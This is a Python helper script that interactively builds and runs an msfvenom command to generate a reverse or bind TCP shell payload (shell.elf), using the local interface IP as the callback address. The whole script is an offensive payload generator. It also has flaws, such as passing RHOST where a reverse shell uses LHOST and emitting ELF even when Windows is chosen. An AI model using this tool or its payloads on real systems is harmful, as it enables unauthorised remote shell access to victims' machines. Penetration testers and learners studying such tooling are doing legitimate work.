#!/bin/python3
"""Interactive helper script for generating a Linux reverse/bind shell payload.

This script prompts the user for target OS, architecture, payload type, port,
and network interface, then builds and runs an `msfvenom` command to produce
an ELF payload named `shell.elf`.
"""

import os
import socket
import fcntl
import struct
import platform
import sys

# This tool relies on Linux-specific interfaces (e.g. /sys/class/net and ioctl),
# so exit early on unsupported platforms.
if not platform.system() == "Linux":
    print(f"{platform.system()} detected, this script only runs on linux, exiting...")
    sys.exit(1)

# Base msfvenom command; payload components are appended by user selections.
command = "msfvenom -p"


def user_choice(options, prompt):
    """Prompt the user to choose from a list of options and extend the command.

    The first selection is appended as the payload name (after `-p`), and later
    selections are appended as path segments separated by `/`.
    """
    while True:
        # Display a numbered menu of the available options.
        if type(options) != range:
            max_num = len(options)
            index = 0
            for item in options:
                index += 1
                print(f"{index}: {item}")
        else:
            max_num = options.stop
        try:
            user_input = int(input(prompt))
            
            if user_input <= max_num and user_input > 0:
                if type(options) == range: return user_input
                else: return user_input - 1
            else:
                raise ValueError("User input out of range")

        except Exception:
            # Keep prompting until the user enters a valid menu number.
            print(f"Input not ok! Try entering a number from 1-{max_num}")


def select_port():
    """Prompt for a TCP port number and validate it is in the 1-65535 range."""
    while True:
        try:
            user_input = int(input("Enter your desired port: "))
            # Valid TCP ports are 1 through 65535.
            if user_input > 0 and user_input < 65536:
                return user_input
            else:
                raise ValueError("Port out of range")
        except Exception:
            print("Input not ok! Please enter a valid port number")


def get_ip(interface):
    """Return the IPv4 address for a network interface, or None if unavailable.

    Uses an ioctl call (`SIOCGIFADDR`) to query the interface address on Linux.
    """
    # Create a UDP socket for the ioctl query (no data is sent).
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Pack the interface name into the struct expected by ioctl.
    iface = struct.pack("256s", interface.encode()[:15])
    try:
        # 0x8915 is SIOCGIFADDR, which returns the interface's address.
        result = fcntl.ioctl(s.fileno(), 0x8915, iface)
        # The IPv4 address is stored in bytes 20-24 of the returned structure.
        return socket.inet_ntoa(result[20:24])
    except OSError:
        # Interface exists but has no IPv4 address (or address lookup failed).
        return None
    finally:
        s.close()


# Step 1: Choose target operating system.
options = ["linux", "windows"]
choice = options[user_choice(options, "Enter your choice: ")]
command = f'{command} {choice}/'

# Step 2: Choose target architecture.
options = ["x64", "x86"]
choice = options[user_choice(options, "Enter your choice: ")]
command = f'{command}{choice}/'

# Step 3: Choose payload type.
options = ["shell_reverse_tcp", "shell_bind_tcp"]
choice = options[user_choice(options, "Enter your choice: ")]
command = f'{command}{choice}'

# Step 4: Choose the local/remote port used by the payload.
options = range(1,65535)
port = user_choice(options, "Enter your desired port: ")

# Step 5: List available network interfaces and let the user pick one with an IPv4 address.
interfaces = os.listdir("/sys/class/net/")
for index, item in enumerate(interfaces, start=1):
    print(f"{index}: {item}")

while True:
    try:
        user_input = int(input("Enter your choice: "))
        # Validate the menu selection before attempting to resolve an IP address.
        if 1 <= user_input <= len(interfaces):
            chosen_iface = interfaces[user_input - 1]
            ip = get_ip(chosen_iface)
            if ip:
                # Only accept interfaces that have a usable IPv4 address.
                break
            print(f"Interface '{chosen_iface}' has no IPv4 address. Please choose another.")
        else:
            print(f"Input not ok! Try entering a number from 1-{len(interfaces)}")
    except ValueError:
        print(f"Input not ok! Try entering a number from 1-{len(interfaces)}")

# Build the final msfvenom command with the selected host/port and output file.
command = f"{command} RHOST={ip} LPORT={port} -f elf > shell.elf"

print("Generating shell...")

# Execute the command to generate the payload file.
os.system(command)

# Show the final command so the user can review or reuse it.
print(command)
